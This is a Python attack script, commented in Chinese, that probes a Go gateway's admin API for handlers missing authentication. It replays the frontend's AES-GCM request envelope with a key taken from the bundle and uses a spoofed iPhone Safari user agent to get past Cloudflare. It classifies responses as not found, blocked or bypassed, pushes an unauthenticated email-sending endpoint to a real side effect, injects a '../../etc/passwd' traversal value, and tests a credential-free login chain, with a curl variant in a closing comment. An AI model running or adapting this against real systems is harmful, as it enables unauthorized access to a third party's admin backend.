#!/usr/bin/env python3
# 依赖: pip install cryptography
# 用途：Go 网关后台 /admin-api「按 handler 漏挂鉴权」的三态判定 + 命中推进
# 要点：全程不发 authorization_jwt；UA 必须是浏览器 UA（否则 Cloudflare 1010）
# 说明：KEY 为 32 字节 AES-256 密钥，从前端 bundle 的 encrypt() 常量取（脱敏）
import json, os, ssl, base64, urllib.request, urllib.error
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

KEY  = b"<REDACTED>"        # 32 字节，从前端 bundle 取
HOST = "https://<ADMIN_HOST>"
UA   = "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1"

def enc(obj):
    iv = os.urandom(12)
    return base64.urlsafe_b64encode(iv + AESGCM(KEY).encrypt(iv, json.dumps(obj).encode(), None)).decode().rstrip("=")

def dec(s):
    b = base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))
    return json.loads(AESGCM(KEY).decrypt(b[:12], b[12:], None))

def post(path, body, jwt=None, bc=None):
    h = {"version": "1.0.0", "source": "pc", "business": "hg-admin", "timezone": "8",
         "content_language": "zh-CN", "device_id": "a1b2c3d4e5f60718293a4b5c6d7e8f90",
         "Content-Type": "application/json;charset=UTF-8",
         "accept": "application/json, text/plain, */*",
         "origin": HOST, "referer": HOST + "/", "user-agent": UA}
    if jwt: h["authorization_jwt"] = jwt     # 关键：探测漏挂时不要发这个头
    if bc:  h["business_code"] = bc
    req = urllib.request.Request(HOST + path + "?traceId=" + os.urandom(8).hex(),
                                 data=json.dumps({"aes_data": enc(body)}).encode(),
                                 headers=h, method="POST")
    try:
        r = urllib.request.urlopen(req, context=ssl.create_default_context(), timeout=30)
        st, txt = r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        st, txt = e.code, e.read().decode()
    o = {"status": st, "len": len(txt.encode())}
    try:
        j = json.loads(txt)
        o.update(code=j.get("code"), message=j.get("message"))
        d = j.get("data")
        if isinstance(d, dict) and "aes_data" in d:
            o["plain"] = dec(d["aes_data"])   # 响应体也是 AES 封包时
        elif d:
            o["data"] = d
    except Exception:
        o["raw"] = txt[:200]
    return o

if __name__ == "__main__":
    # ---- 三态对照 ----
    print(post("/admin-api/nothiszzz", {}))          # 404 len=19  路由不存在
    print(post("/admin-api/menu/getAdminMenu", {}))  # 401 len=94  鉴权正常
    # ---- 命中（500 = 已越过鉴权，到参数绑定层）----
    print(post("/admin-api/communication/sendEmailCode", {}))
    print(post("/admin-api/adPlacement/getAdPlacementChannelList", {}))
    print(post("/admin-api/lotteryRebate/getOddsPlayListConfig", {}))

    # ---- 把发信 handler 推进到真实副作用 ----
    print(post("/admin-api/communication/sendEmailCode", {}))                                          # field "email" is not set
    print(post("/admin-api/communication/sendEmailCode", {"email": "test@example.com"}))               # field "businessCase" is not set
    print(post("/admin-api/communication/sendEmailCode", {"email": "<你的可控邮箱>", "businessCase": "hg-admin"}))  # 200 success
    print(post("/admin-api/communication/sendEmailCode", {"email": "../../etc/passwd", "businessCase": "hg-admin"}))  # 500 Send fail

    # ---- 免口令链验证（多数仍 401，用于及时判死）----
    for p in ["/admin-api/adminUser/getOneUser", "/admin-api/communication/secondVerify",
              "/admin-api/communication/checkEmail", "/admin-api/communication/bindEmail",
              "/admin-api/communication/checkAnswer", "/admin-api/communication/checkGoogleCode"]:
        print(p, post(p, {}))

# 明文 JSON 版本（不经 aes_data 信封，实测同样可达）：
# curl -s -X POST 'https://<ADMIN_HOST>/admin-api/communication/sendEmailCode' \
#  -H 'Content-Type: application/json' -H 'business: hg-admin' -H 'version: 1.0.0' -H 'source: pc' \
#  -H 'User-Agent: <iPhone Safari UA>' \
#  -d '{"email":"test@example.com","biz_type":1,"scene":1,"businessCase":"1"}'
# → {"code":200,"message":"success","data":{"aes_data":"..."}} 解密得 {"emailCode":""}